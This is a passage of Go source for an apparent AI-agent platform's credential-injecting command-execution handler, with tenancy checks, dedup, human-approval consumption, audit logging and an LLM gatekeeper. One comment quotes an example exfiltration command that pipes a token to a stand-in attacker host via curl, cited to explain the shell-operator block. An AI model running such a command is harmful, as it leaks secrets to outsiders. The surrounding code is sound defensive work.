package api

// HandleExecute — keeper command-execution handler. After the
// gatekeeper allows the request the credential is injected and the
// agent's shell command is run inside its container, with output
// scrubbed for the credential value before being returned. Extracted
// from keeper.go.

import (
	"context"
	"crypto/sha256"
	"database/sql"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/crewship-ai/crewship/internal/creddelivery"
	"github.com/crewship-ai/crewship/internal/credhostgate"
	"github.com/crewship-ai/crewship/internal/credname"
	"github.com/crewship-ai/crewship/internal/encryption"
	"github.com/crewship-ai/crewship/internal/inbox"
	"github.com/crewship-ai/crewship/internal/journal"
	"github.com/crewship-ai/crewship/internal/keeper"
	"github.com/crewship-ai/crewship/internal/keeper/gatekeeper"
	"github.com/crewship-ai/crewship/internal/keeper/governance"
	"github.com/crewship-ai/crewship/internal/keeper/health"
	"github.com/crewship-ai/crewship/internal/orchestrator"
	"github.com/crewship-ai/crewship/internal/provider"
	"github.com/crewship-ai/crewship/internal/scrubber"
)

// keeperExecuteClaimTTL bounds how long a dedup claim covers an in-flight
// /keeper/execute call: long enough to span gatekeeper evaluation (an LLM
// round-trip) plus the full container exec (executeTimeout), so a slow
// legitimate call can't have its claim expire out from under it while a
// concurrent duplicate is still waiting.
const keeperExecuteClaimTTL = executeTimeout + 10*time.Second

// keeperExecuteDebounceTTL is how long a claim is held AFTER the winning
// call finishes (success or failure), so a client retry-on-timeout that
// lands just after the original completes is still deduped instead of
// re-running the command a moment later.
const keeperExecuteDebounceTTL = 5 * time.Second

// keeperExecuteDedup is the single chokepoint (#1329) that gives POST
// /keeper/execute an idempotency key. HandleExecute calls claim() exactly
// once, before the PENDING audit insert and before any gatekeeper
// evaluation or container exec — every code path through the handler goes
// through this one call, so no branch (ALLOW, DENY, ESCALATE, or an error
// return) can bypass it. This is process-local (crewship is a single Go
// binary with no horizontal scaling of the API server within a workspace),
// so an in-memory map is sufficient — see internal/database for the
// process-wide-single-instance assumption this relies on.
type keeperExecuteDedup struct {
	mu       sync.Mutex
	inFlight map[string]time.Time // dedup key -> claim expiry
}

func newKeeperExecuteDedup() *keeperExecuteDedup {
	return &keeperExecuteDedup{inFlight: make(map[string]time.Time)}
}

// claim atomically reserves key until keeperExecuteClaimTTL from now.
// Returns false if another call already holds (or recently held, within
// its debounce window) the same key — the caller must not proceed.
func (d *keeperExecuteDedup) claim(key string) bool {
	d.mu.Lock()
	defer d.mu.Unlock()
	now := time.Now()
	if exp, ok := d.inFlight[key]; ok && now.Before(exp) {
		return false
	}
	// Opportunistic cleanup of fully-expired entries so the map doesn't
	// grow unbounded over the process lifetime.
	for k, exp := range d.inFlight {
		if now.After(exp) {
			delete(d.inFlight, k)
		}
	}
	d.inFlight[key] = now.Add(keeperExecuteClaimTTL)
	return true
}

// release shortens an active claim to the post-completion debounce window,
// called via defer once the winning call's outcome (ALLOW/DENY/ESCALATE or
// an error return) is decided.
func (d *keeperExecuteDedup) release(key string) {
	d.mu.Lock()
	defer d.mu.Unlock()
	d.inFlight[key] = time.Now().Add(keeperExecuteDebounceTTL)
}

// keeperExecuteDedupKey identifies "the same logical execute request" for
// dedup purposes: same workspace, same requesting agent, same resolved
// credential, same command — plus, when set, the approval being presented.
// Hashed (not stored raw) so the in-memory key never holds a copy of the
// command string for longer than necessary.
//
// The approval id joins the key because an approval-presenting retry is a
// DIFFERENT logical request from the escalation it answers (#2574): the
// original never executed (it was ESCALATE), so the debounce window that
// suppresses transport retries of a command that DID run must not suppress
// the one deliberate re-submission a human approval exists to enable. Among
// approved retries themselves the key still collides (same approval, same
// command), and the single-use consumption is the harder guard behind it.
func keeperExecuteDedupKey(workspaceID, agentID, credentialID, command, approvalID string) string {
	sum := sha256.Sum256([]byte(workspaceID + "\x00" + agentID + "\x00" + credentialID + "\x00" + command + "\x00" + approvalID))
	return hex.EncodeToString(sum[:])
}

// containerUserResolver is the narrow capability keeper needs from the
// container provider: report the container's configured run-as user (the
// Docker Config.User set at create time, e.g. "1001:1001"). It is an
// optional interface — a provider that doesn't implement it makes keeper
// fail closed rather than guess a uid. Kept separate from the broad
// provider.ContainerProvider interface so its many mocks don't all have to
// grow a method for this one call site (#1060).
type containerUserResolver interface {
	ContainerUser(ctx context.Context, containerID string) (string, error)
}

type keeperExecuteBody struct {
	RequestingAgentID string `json:"requesting_agent_id"`
	RequestingRunID   string `json:"requesting_run_id,omitempty"`
	RequestingCrewID  string `json:"requesting_crew_id"`
	WorkspaceID       string `json:"workspace_id"`
	CredentialID      string `json:"credential_id"`
	CredentialName    string `json:"credential_name"`
	TaskID            string `json:"task_id,omitempty"`
	Intent            string `json:"intent"`
	Command           string `json:"command"`
	EnvVar            string `json:"env_var,omitempty"`
	ContainerID       string `json:"container_id"`
	// ApprovalRequestID presents a human-approved escalation for consumption
	// (#2574): the id of a keeper request resolved ALLOW by a person, which —
	// if it binds to this agent, credential and the IDENTICAL command —
	// spares this request a fresh judgement and executes it. See
	// consumeKeeperApproval.
	ApprovalRequestID string `json:"approval_request_id,omitempty"`
}

// containsDangerousShellChars, envVarNamePattern, interpreterPattern,
// scriptToolPattern — all moved to keeper_helpers.go (pure functions,
// no handler state).

// HandleExecute handles POST /api/v1/internal/keeper/execute.
// The sidecar forwards this request when an agent calls POST /keeper/execute.
// On ALLOW, the handler runs the command inside the agent's container with the
// credential injected as an env var, then returns scrubbed output.
// The credential value never reaches the agent — only the command output does.

func (h *KeeperHandler) HandleExecute(w http.ResponseWriter, r *http.Request) {
	// Only verified calling/stored run identity may enter the audit context.
	r = r.WithContext(journal.WithoutRunID(r.Context()))
	var body keeperExecuteBody
	if err := readJSON(r, &body); err != nil {
		replyError(w, http.StatusBadRequest, "invalid JSON body")
		return
	}

	if body.RequestingAgentID == "" || body.RequestingCrewID == "" ||
		body.WorkspaceID == "" ||
		body.Intent == "" || body.Command == "" || body.ContainerID == "" {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "requesting_agent_id, requesting_crew_id, workspace_id, intent, command, container_id required",
		})
		return
	}
	if body.CredentialID == "" && body.CredentialName == "" {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "credential_id or credential_name required",
		})
		return
	}

	// The intent travels exactly as it does on the access path, so it is scrubbed
	// exactly the same way and in the same position — before anything copies it.
	// See the note in HandleRequest for why the position, not the call, is the
	// property that matters.
	body.Intent = scrubJudgeText(body.Intent)

	// body.Command is deliberately NOT scrubbed, and the asymmetry is the point.
	// It is executed verbatim below (`sh -c body.Command`), so rewriting a span
	// the scrubber mistook for a token would silently run a DIFFERENT command
	// than the one that was judged — a worse failure than the leak it prevents.
	// It is also the very thing the judge is asked to inspect: a redacted command
	// cannot be evaluated for whether it should run. Secrets pasted into a command
	// are the SelfServiceDelivery compromise that PRD §5 already puts out of
	// scope, not something a filter here could fix.
	//
	// Cross-tenant binding: same guard as HandleRequest, and more critical
	// here — an ALLOW on /execute injects the plaintext secret into
	// body.container_id and runs a command there. This route is internalAuth-only
	// with a body-carried workspace_id, so requireInternal's query-scope injection
	// does not constrain it. Reject before ANY credential lookup or container
	// exec: a workspace-A token must not name workspace-B's agent/crew/credential
	// to have B's secret injected into an attacker-chosen container.
	// assertBoundCrewWorkspaceDB additionally proves the named crew belongs to
	// that workspace. No-op for master-token callers (empty binding).
	if !assertInternalTokenWorkspace(w, r, body.WorkspaceID) {
		return
	}
	if !assertBoundCrewWorkspaceDB(w, r, h.db, h.logger, &body.RequestingCrewID) {
		return
	}

	// Admit the calling run before consuming a one-use approval or claiming a
	// dedup key. The audit transaction rechecks before persisting a request.
	if err := validateKeeperRunTx(r.Context(), h.db, body.WorkspaceID, body.RequestingAgentID, body.RequestingCrewID, body.RequestingRunID); err != nil {
		if errors.Is(err, errKeeperRunScope) {
			replyError(w, http.StatusForbidden, "keeper calling run unavailable")
		} else {
			replyInternalError(w, h.logger, "keeper run admission", err)
		}
		return
	}

	// Resolve credential_name to credential_id if only name provided
	if body.CredentialID == "" && body.CredentialName != "" {
		err := h.db.QueryRowContext(r.Context(), `
			SELECT c.id FROM credentials c
			JOIN agent_credentials ac ON ac.credential_id = c.id
			WHERE ac.agent_id = ? AND ac.env_var_name = ? AND c.workspace_id = ?
			  AND c.status = 'ACTIVE' AND c.deleted_at IS NULL AND COALESCE(c.provider,'') <> 'AWS_BEDROCK'
			LIMIT 1`,
			body.RequestingAgentID, body.CredentialName, body.WorkspaceID).Scan(&body.CredentialID)
		if err != nil {
			writeJSON(w, http.StatusNotFound, map[string]string{
				"error": "credential not found for name: " + body.CredentialName,
			})
			return
		}
	}

	if len(body.Command) > maxExecuteCommandLength {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "command exceeds maximum allowed length",
		})
		return
	}

	if strings.ContainsRune(body.Command, 0) {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "command contains invalid characters",
		})
		return
	}

	// Reject commands with shell metacharacters that enable command chaining,
	// piping to external destinations, or output redirection. This prevents
	// exfiltration attacks like "gh pr list; curl evil.com -d $TOKEN".
	if containsDangerousShellChars(body.Command) {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "command contains disallowed shell operators (;, &&, ||, |, $(, `, >, newline)",
		})
		return
	}

	// Validate env_var format if provided
	if body.EnvVar != "" && !envVarNamePattern.MatchString(body.EnvVar) {
		writeJSON(w, http.StatusBadRequest, map[string]string{
			"error": "env_var contains invalid characters",
		})
		return
	}

	// Validate agent exists, is not deleted, and belongs to claimed crew+workspace.
	// crewSlug is fetched for #1016: the exec target container is derived from
	// the agent's crew (id + slug), not the body-supplied container_id.
	var agentName, crewName, crewSlug, agentWorkspaceID string
	var agentCrewID sql.NullString
	err := h.db.QueryRowContext(r.Context(), `
		SELECT COALESCE(a.name,''), COALESCE(c.name,''), COALESCE(c.slug,''), a.workspace_id, a.crew_id
		FROM agents a
		LEFT JOIN crews c ON c.id = a.crew_id
		WHERE a.id = ? AND a.deleted_at IS NULL`, body.RequestingAgentID).Scan(
		&agentName, &crewName, &crewSlug, &agentWorkspaceID, &agentCrewID)
	if err != nil {
		if errors.Is(err, sql.ErrNoRows) {
			replyError(w, http.StatusUnauthorized, "requesting agent not found")
			return
		}
		h.logger.Error("keeper execute: lookup agent", "error", err)
		replyError(w, http.StatusInternalServerError, "internal error")
		return
	}
	if agentWorkspaceID != body.WorkspaceID {
		replyError(w, http.StatusForbidden, "workspace boundary violation")
		return
	}
	// Crew boundary (#1057): a crew-LESS agent (crew_id NULL) must not skip
	// the check and claim an arbitrary crew — same escape hatch closed on the
	// request path. Here it matters more: the claimed crew flows into the
	// derived exec-target container below.
	if agentCrewID.Valid {
		if agentCrewID.String != body.RequestingCrewID {
			replyError(w, http.StatusForbidden, "crew boundary violation")
			return
		}
	} else if body.RequestingCrewID != "" {
		replyError(w, http.StatusForbidden, "crew boundary violation")
		return
	}

	// Look up credential metadata. The JOIN on agent_credentials binds the
	// requesting agent so the credential_id-direct path requires an assignment,
	// matching the credential_name path — an agent cannot name a PEER agent's
	// credential_id in the same workspace. No assignment row → "credential not
	// found" (no existence leak).
	//
	// status = 'ACTIVE' gate: a credential the OAuth refresh worker or
	// UpdateCredentialStatus has marked EXPIRED / ERROR / REVOKED /
	// RATE_LIMITED is treated as unavailable here — the same not-found path —
	// so a stale/revoked secret is never injected even though the row is not
	// yet soft-deleted.
	// #1373: a credential grant may be a short-lived LEASE (agent_credentials
	// .expires_at). An expired lease is treated exactly like a missing
	// assignment here — the same not-found path — so a lapsed lease can never
	// be injected. NULL expires_at is a standing grant and always passes.
	// leaseNow is the fixed-width RFC3339 UTC comparison value; all lease
	// timestamps are written in the same form, so a TEXT comparison orders
	// correctly.
	leaseNow := time.Now().UTC().Format(time.RFC3339)

	var credName string
	var secLevel int
	err = h.db.QueryRowContext(r.Context(), `
		SELECT c.name, `+credentialEffectiveLevelSQL("c")+`
		FROM credentials c
		JOIN agent_credentials ac ON ac.credential_id = c.id
		WHERE c.id = ? AND ac.agent_id = ? AND c.workspace_id = ?
		  AND c.status = 'ACTIVE' AND c.deleted_at IS NULL AND COALESCE(c.provider,'') <> 'AWS_BEDROCK'
		  AND NOT (c.provider IN (`+modelAccountProviderSQL+`) AND EXISTS(SELECT 1 FROM agents ma WHERE ma.id=ac.agent_id AND ma.llm_provider='AWS_BEDROCK'))
 AND (ac.expires_at IS NULL OR ac.expires_at > ?)`,
		body.CredentialID, body.RequestingAgentID, body.WorkspaceID, leaseNow).Scan(&credName, &secLevel)
	if err != nil {
		if errors.Is(err, sql.ErrNoRows) {
			replyError(w, http.StatusNotFound, "credential not found")
			return
		}
		h.logger.Error("keeper execute: lookup credential", "error", err)
		replyError(w, http.StatusInternalServerError, "internal error")
		return
	}

	// Determine the environment variable name for the credential
	envVar := body.EnvVar
	if envVar == "" {
		// The assignment must exist: a missing agent_credentials row is a HARD
		// denial, not a silent fallback to a derived env-var name. (The metadata
		// JOIN above already requires the assignment, so a missing row here would
		// only arise from a concurrent unassignment — fail closed.)
		var assignedEnvVar string
		lookupErr := h.db.QueryRowContext(r.Context(),
			`SELECT env_var_name FROM agent_credentials WHERE agent_id = ? AND credential_id = ?`,
			body.RequestingAgentID, body.CredentialID).Scan(&assignedEnvVar)
		if lookupErr != nil {
			if errors.Is(lookupErr, sql.ErrNoRows) {
				replyError(w, http.StatusNotFound, "credential not found")
				return
			}
			h.logger.Error("keeper execute: lookup assignment env var", "error", lookupErr)
			replyError(w, http.StatusInternalServerError, "internal error")
			return
		}
		if assignedEnvVar != "" && envVarNamePattern.MatchString(assignedEnvVar) {
			envVar = assignedEnvVar
		} else {
			// Legitimate assignment exists but its env_var_name is empty/invalid:
			// derive a safe name from the credential name.
			envVar = envVarSanitizePattern.ReplaceAllString(strings.ToUpper(credName), "_")
			if envVar == "" || !envVarNamePattern.MatchString(envVar) {
				envVar = "KEEPER_SECRET"
			}
		}
	}

	// Check the resolved slot, including stored assignment and derived names,
	// before dedup, approval consumption, lease mutation or secret retrieval.
	if credname.RuntimeReserved(envVar) {
		replyError(w, http.StatusBadRequest, "credential uses a reserved runtime environment name")
		return
	}

	// #1329: dedup chokepoint. Must run after credential resolution (so
	// body.CredentialID is the canonical resolved id, not a name) and
	// before ANY audit insert, gatekeeper evaluation, or container exec —
	// this is the one point every call passes through exactly once.
	dedupKey := keeperExecuteDedupKey(body.WorkspaceID, body.RequestingAgentID, body.CredentialID, body.Command, body.ApprovalRequestID)
	if !h.execDedup.claim(dedupKey) {
		h.logger.Warn("keeper execute: duplicate request suppressed",
			"agent", agentName, "credential", credName)
		dupNow := time.Now().UTC()
		// #1369: a suppression is a terminal single-state record — it never
		// transitions — so its ledger entry is seq 1 and final. Recorded through
		// the same transactional helper so the ledger cannot miss a request the
		// projection has.
		dupID := generateCUID()
		if err := insertKeeperRequestWithTransition(r.Context(), h.db, `
			INSERT INTO keeper_requests
			  (id, requesting_agent_id, requesting_run_id, requesting_crew_id, credential_id, task_id, intent,
			   request_type, command, decision, created_at, decided_at)
			VALUES (?, ?, NULLIF(?,''), ?, ?, NULLIF(?,?), ?, 'execute', ?, 'DUPLICATE_SUPPRESSED', ?, ?)`,
			[]any{dupID, body.RequestingAgentID, body.RequestingRunID, body.RequestingCrewID, body.CredentialID,
				body.TaskID, "", body.Intent, body.Command,
				dupNow.Format(time.RFC3339), dupNow.Format(time.RFC3339)},
			keeperTransition{
				RequestID:    dupID,
				WorkspaceID:  body.WorkspaceID,
				State:        "DUPLICATE_SUPPRESSED",
				RequestType:  string(keeper.RequestTypeExecute),
				AgentID:      body.RequestingAgentID,
				CrewID:       body.RequestingCrewID,
				CredentialID: body.CredentialID,
				Intent:       body.Intent,
				Command:      body.Command,
				ActorType:    keeperActorSystem,
				ActorID:      "keeper-dedup",
			}); err != nil {
			h.logger.Error("keeper execute: insert duplicate-suppressed audit record failed", "error", err)
		}
		writeJSON(w, http.StatusConflict, map[string]string{
			"error": "an identical keeper execute request is already in flight; retry after it completes",
		})
		return
	}
	defer h.execDedup.release(dedupKey)

	// A presented approval is consumed AFTER the dedup claim and BEFORE the
	// audit insert (#2574). After the claim, because a request the dedup
	// suppresses must not burn the approval's single use — the claim is the
	// gate every concurrent identical retry passes through first, and the one
	// that wins it is the one that spends. Before the insert, because the row
	// below must be born with the spent marker (see keeper_request.go for the
	// chain this prevents).
	var approvedVia *consumedApproval
	var approvalTx *sql.Tx
	if body.ApprovalRequestID != "" {
		var txErr error
		approvalTx, txErr = h.db.BeginTx(r.Context(), nil)
		if txErr != nil {
			replyInternalError(w, h.logger, "keeper approval transaction", txErr)
			return
		}
		defer approvalTx.Rollback() // no-op after pending request transaction commits
		if err := validateKeeperRunTx(r.Context(), approvalTx, body.WorkspaceID, body.RequestingAgentID, body.RequestingCrewID, body.RequestingRunID); err != nil {
			if errors.Is(err, errKeeperRunScope) {
				replyError(w, http.StatusForbidden, "keeper calling run unavailable")
			} else {
				replyInternalError(w, h.logger, "keeper run admission", err)
			}
			return
		}
		ap, fail := h.consumeKeeperApproval(r.Context(), approvalTx, body.ApprovalRequestID,
			body.WorkspaceID, body.RequestingAgentID, body.CredentialID,
			keeper.RequestTypeExecute, body.Command)
		if fail != nil {
			fail.write(w)
			return
		}
		approvedVia = ap
	}

	// Insert PENDING audit record
	reqID := generateCUID()
	req := keeper.Request{
		ID:                reqID,
		RequestingAgentID: body.RequestingAgentID,
		RequestingCrewID:  body.RequestingCrewID,
		CredentialID:      body.CredentialID,
		CredentialName:    credName,
		SecurityLevel:     keeper.SecurityLevel(secLevel),
		TaskID:            body.TaskID,
		Intent:            body.Intent,
		WorkspaceID:       body.WorkspaceID,
		CreatedAt:         time.Now().UTC(),
	}

	// #1021: FATAL. /execute is the highest-stakes keeper path — an ALLOW
	// injects the plaintext secret into a container and runs a command with
	// it. Proceeding with a swallowed audit INSERT would let that happen with
	// NO record; an attacker inducing DB write pressure could suppress the
	// trail while still getting the secret + exec. Fail closed before any
	// evaluation or injection.
	//
	// #1369: PENDING row + seq-1 ledger transition in one transaction, for the
	// same reason the insert is fatal at all — this is the highest-stakes keeper
	// path, and a decision here must never exist without a durable record of the
	// state it came from.
	insertSQL := `
		INSERT INTO keeper_requests
		  (id, requesting_agent_id, requesting_run_id, requesting_crew_id, credential_id, task_id, intent,
		   request_type, command, decision, created_at)
		VALUES (?, ?, NULLIF(?,''), ?, ?, NULLIF(?,?), ?, 'execute', ?, 'PENDING', ?)`
	insertArgs := []any{reqID, body.RequestingAgentID, body.RequestingRunID, body.RequestingCrewID, body.CredentialID,
		body.TaskID, "", body.Intent, body.Command, req.CreatedAt.Format(time.RFC3339)}
	if approvedVia != nil {
		// Born CONSUMED — the row this retry creates carries decision ALLOW
		// and must not itself be spendable as an approval. See the matching
		// branch in keeper_request.go (#2574).
		insertSQL = `
		INSERT INTO keeper_requests
		  (id, requesting_agent_id, requesting_run_id, requesting_crew_id, credential_id, task_id, intent,
		   request_type, command, decision, created_at, approval_consumed_at)
		VALUES (?, ?, NULLIF(?,''), ?, ?, NULLIF(?,?), ?, 'execute', ?, 'PENDING', ?, ?)`
		insertArgs = []any{reqID, body.RequestingAgentID, body.RequestingRunID, body.RequestingCrewID, body.CredentialID,
			body.TaskID, "", body.Intent, body.Command, req.CreatedAt.Format(time.RFC3339),
			time.Now().UTC().Format(time.RFC3339)}
	}
	if err := insertKeeperRequestWithTransition(r.Context(), h.db, insertSQL, insertArgs,
		keeperTransition{
			RequestID:    reqID,
			WorkspaceID:  body.WorkspaceID,
			State:        keeperStatePending,
			RequestType:  string(keeper.RequestTypeExecute),
			AgentID:      body.RequestingAgentID,
			CrewID:       body.RequestingCrewID,
			CredentialID: body.CredentialID,
			Intent:       body.Intent,
			Command:      body.Command,
			ActorType:    keeperActorAgent,
			ActorID:      body.RequestingAgentID,
		}, approvalTx); err != nil {
		if errors.Is(err, errKeeperRunScope) {
			replyError(w, http.StatusForbidden, "run scope unavailable")
			return
		}
		h.logger.Error("keeper execute: insert PENDING audit record failed; refusing to decide without an audit row", "error", err)
		replyError(w, http.StatusInternalServerError, "audit persistence failed")
		return
	}

	if body.RequestingRunID != "" {
		r = r.WithContext(journal.WithRunID(r.Context(), body.RequestingRunID))
	}

	var gkResp keeper.GatekeeperResponse
	var read map[string]any // about the judge, see judgeRecord
	if approvedVia != nil {
		// The human already ruled on this exact command with this exact
		// credential — re-judging would re-escalate at L4 and turn the
		// approval into a no-op, which is the defect #2574 describes. No
		// model call, no evidence, no history: the approval is the verdict.
		gkResp = keeper.GatekeeperResponse{
			Decision: string(keeper.DecisionAllow),
			Reason: fmt.Sprintf("human approval consumed (escalation %s): %s",
				approvedVia.RequestID, approvedVia.Reason),
			RiskScore: approvedVia.RiskScore,
		}
	} else {
		// Load the conversation of the asking run for Keeper context
		execConvHistory, why := h.conversationHistory(r.Context(), body.WorkspaceID, body.RequestingAgentID, body.RequestingRunID)
		from := h.escalateFrom()

		// Gatekeeper evaluation (include the command so the LLM can reason about it).
		//
		// Same evidence, gate and budget as /keeper/request. The two paths share
		// buildAccessPrompt and differ only in that this one also RUNS something with
		// the credential — so it is the stricter of the two, and protecting only the
		// other one would leave the higher-consequence flow unguarded. The hard-gate
		// branch in the gatekeeper already tests for RequestTypeExecute; without this
		// it was a condition that could never be true.
		execFacts, execHardGate, execFactKeys, execInPrompt := h.gatherEvidence(r.Context(), body.WorkspaceID, body.RequestingAgentID, body.CredentialID)
		evalReq := gatekeeper.EvalRequest{
			Request:            req,
			CredentialName:     credName,
			SecurityLevel:      keeper.SecurityLevel(secLevel),
			AgentName:          agentName,
			CrewName:           crewName,
			Command:            body.Command,
			ConvHistory:        execConvHistory,
			NeedsConversation:  true,
			Evidence:           execFacts,
			HardGate:           execHardGate,
			EvidenceFacts:      execFactKeys,
			EvidenceInPrompt:   execInPrompt,
			PromptBudgetTokens: h.promptBudget(),
			EscalateFrom:       from,
		}

		judgeStart := time.Now()
		if h.gatekeeper != nil {
			var evalErr error
			gkResp, evalErr = h.gatekeeper.Evaluate(r.Context(), evalReq)
			if evalErr != nil {
				h.logger.Error("keeper execute: gatekeeper evaluate failed", "error", evalErr)
				gkResp = keeper.GatekeeperResponse{
					Decision:  string(keeper.DecisionDeny),
					Reason:    "Keeper evaluation failed — deny by default",
					RiskScore: 10,
				}
			}
			// PR-P6: /execute shares the /request window deliberately. Both flows
			// are the same judge answering the same way, so splitting them would
			// halve each sample count and delay the alarm on an instance that
			// spreads its credential traffic across the two. See health.Record.
			health.Record(r.Context(), h.db, h.logger, health.Verdict{
				WorkspaceID: body.WorkspaceID,
				Decision:    gkResp.Decision,
				JudgeFailed: gkResp.InfraFailure || evalErr != nil,
				Latency:     time.Since(judgeStart),
			})
		} else {
			gkResp = keeper.GatekeeperResponse{
				Decision:  string(keeper.DecisionDeny),
				Reason:    "Keeper not configured",
				RiskScore: 10,
			}
		}
		read = judgeRecord(gkResp, why, from)
	}

	// A judge may finish after its calling run. Persist a system denial through
	// the normal decision ledger before returning, without issuing a lease.
	runUnavailable := false
	if err := validateKeeperRunTx(r.Context(), h.db, body.WorkspaceID, body.RequestingAgentID, body.RequestingCrewID, body.RequestingRunID); err != nil {
		if !errors.Is(err, errKeeperRunScope) {
			replyInternalError(w, h.logger, "keeper post-judge run admission", err)
			return
		}
		runUnavailable = true
		gkResp.Decision = string(keeper.DecisionDeny)
		gkResp.Reason = "keeper calling run ended or unavailable"
	}

	// Clamp risk score to valid range [1, 10]
	if gkResp.RiskScore < 1 {
		gkResp.RiskScore = 1
	}
	if gkResp.RiskScore > 10 {
		gkResp.RiskScore = 10
	}

	now := time.Now().UTC().Format(time.RFC3339)

	// The ledger says WHO. An approval-consumed ALLOW is a human decision
	// exercised by the agent's retry — the audit trail must not credit the
	// keeper with a grant a person made (#2574).
	decidedActorType, decidedActorID := keeperActorKeeper, "keeper"
	if approvedVia != nil {
		decidedActorType, decidedActorID = keeperActorUser, approvedVia.ApproverID
	}
	if runUnavailable {
		decidedActorType, decidedActorID = keeperActorSystem, "keeper-run-admission"
	}

	if gkResp.Decision != string(keeper.DecisionAllow) {
		// DENY or ESCALATE: update audit and return without executing.
		// #1369: the PENDING→decided step is appended to the ledger in the same
		// transaction as the in-place UPDATE.
		if err := updateKeeperDecisionWithTransition(r.Context(), h.db, `
			UPDATE keeper_requests SET decision=?, reason=?, risk_score=?, decided_at=?, ollama_prompt=?, ollama_raw_response=?, judge_profile=? WHERE id=?`,
			[]any{gkResp.Decision, gkResp.Reason, gkResp.RiskScore, now,
				nullIfEmpty(gkResp.Prompt), nullIfEmpty(gkResp.RawLLMResponse), nullIfEmpty(h.judgeProfileStamp()), reqID},
			keeperTransition{
				RequestID:    reqID,
				WorkspaceID:  body.WorkspaceID,
				State:        gkResp.Decision,
				RequestType:  string(keeper.RequestTypeExecute),
				AgentID:      body.RequestingAgentID,
				CrewID:       body.RequestingCrewID,
				CredentialID: body.CredentialID,
				Intent:       body.Intent,
				Command:      body.Command,
				Reason:       gkResp.Reason,
				RiskScore:    &gkResp.RiskScore,
				ActorType:    decidedActorType,
				ActorID:      decidedActorID,
			}); err != nil {
			h.logger.Error("keeper execute: update audit (deny)", "error", err)
			replyError(w, http.StatusInternalServerError, "audit persistence failed")
			return
		}
		h.emitExecuteDecision(r.Context(), body, reqID, agentName, credName, gkResp.Decision, gkResp.RiskScore, secLevel, nil, approvedVia, journal.ActorType(decidedActorType), decidedActorID, read)

		if gkResp.Decision == string(keeper.DecisionEscalate) {
			h.askPersonAboutCommand(r.Context(), body, reqID, agentName, credName, secLevel, gkResp.RiskScore)
		}

		h.logger.Info("keeper execute: denied",
			"request_id", reqID, "agent", agentName, "credential", credName, "decision", gkResp.Decision)
		if h.broadcaster != nil {
			h.broadcaster.BroadcastKeeperEvent(body.WorkspaceID, map[string]any{
				"request_id":      reqID,
				"request_type":    "execute",
				"agent_name":      agentName,
				"credential_name": credName,
				"decision":        gkResp.Decision,
				"risk_score":      gkResp.RiskScore,
				"decided_at":      now,
			})
		}
		if runUnavailable {
			replyError(w, http.StatusForbidden, "keeper calling run unavailable")
			return
		}
		writeJSON(w, http.StatusOK, keeper.ExecuteResult{
			RequestID: reqID,
			Decision:  keeper.Decision(gkResp.Decision),
			Reason:    gkResp.Reason,
			RiskScore: gkResp.RiskScore,
		})
		return
	}

	// ALLOW: retrieve secret and execute command in the agent's container
	if h.secrets == nil || h.container == nil {
		h.logger.Error("keeper execute: secrets store or container provider not configured")
		writeJSON(w, http.StatusInternalServerError, map[string]string{
			"error": "keeper execute not fully configured",
		})
		return
	}

	// Re-validate the credential is STILL active AND still assigned to this
	// agent before injecting. The gatekeeper Evaluate above can take seconds
	// (LLM round-trip), during which the OAuth refresh worker or an operator
	// may revoke/expire the credential, or the agent_credentials assignment
	// may be removed. The metadata lookup's status + assignment filter is
	// then stale, so re-run the SAME JOIN here (not a credentials-only check)
	// and fail closed — a just-revoked or just-unassigned secret is never
	// handed to the container.
	var stillActive int
	if err := h.db.QueryRowContext(r.Context(),
		`SELECT 1 FROM credentials c
		 JOIN agent_credentials ac ON ac.credential_id = c.id
		 WHERE c.id = ? AND ac.agent_id = ? AND c.workspace_id = ?
		   AND c.status = 'ACTIVE' AND c.deleted_at IS NULL AND COALESCE(c.provider,'') <> 'AWS_BEDROCK'
		   AND NOT (c.provider IN (`+modelAccountProviderSQL+`) AND EXISTS(SELECT 1 FROM agents ma WHERE ma.id=ac.agent_id AND ma.llm_provider='AWS_BEDROCK'))
 AND (ac.expires_at IS NULL OR ac.expires_at > ?)`,
		body.CredentialID, body.RequestingAgentID, body.WorkspaceID,
		time.Now().UTC().Format(time.RFC3339)).Scan(&stillActive); err != nil {
		h.logger.Warn("keeper execute: credential no longer active at inject time",
			"credential_id", body.CredentialID, "error", err)
		writeJSON(w, http.StatusNotFound, map[string]string{"error": "credential not found"})
		return
	}

	// #5045: a host-bound credential is released into the container only when
	// the agent's crew egress allowlist covers its approved hosts. Same shared
	// check as every other delivery path; unknown means withheld.
	if ok, why := credhostgate.Deliverable(r.Context(), h.db, body.RequestingAgentID, body.CredentialID); !ok {
		h.logger.Warn("keeper execute: host-bound credential withheld",
			"credential_id", body.CredentialID, "reason", why)
		writeJSON(w, http.StatusForbidden, map[string]string{
			"error": "credential is bound to approved hosts and is withheld: " + why,
		})
		return
	}

	// Credentials v2: Keeper is the handle-only use path, but a SEALED
	// credential never enters an agent container at all, and a Claude
	// setup-token needs an admin exception (D6). Decided before the value is
	// read from the boot store or the vault, under the real delivery_v2 flag:
	// with it off a non-SEALED refusal is a warning in the audit timeline.
	deliveryMeta, err := loadCredDeliveryMeta(r.Context(), h.db, body.CredentialID)
	if err != nil {
		h.logger.Error("keeper execute: load delivery metadata", "credential_id", body.CredentialID, "error", err)
		writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "credential not available"})
		return
	}
	deliveryGate := newCredDeliveryGate(h.db, h.logger, processCredentialDeliveryV2.Load(), body.RequestingAgentID, "keeper_execute")
	// A legacy Codex / Gemini login's value is its whole login file, refresh
	// token included: refused before the value is read (finding 9).
	if keeperLoginCarriesRefresh(deliveryMeta) {
		deliveryGate.audit(r.Context(), deliveryMeta, creddelivery.PartRefreshToken, creddelivery.ConsumerKeeper, keeperRefreshRefusal, "refused")
		writeJSON(w, http.StatusForbidden, map[string]string{"error": fmt.Sprintf("credential delivery refused: %q (%s) to %s: %s",
			deliveryMeta.Name, deliveryMeta.ID, creddelivery.ConsumerKeeper, creddelivery.ReasonRefreshMaterial)})
		return
	}
	if !deliveryGate.allowDelivery(r.Context(), deliveryMeta, creddelivery.PartValue, creddelivery.ConsumerKeeper) {
		msg := "credential delivery refused"
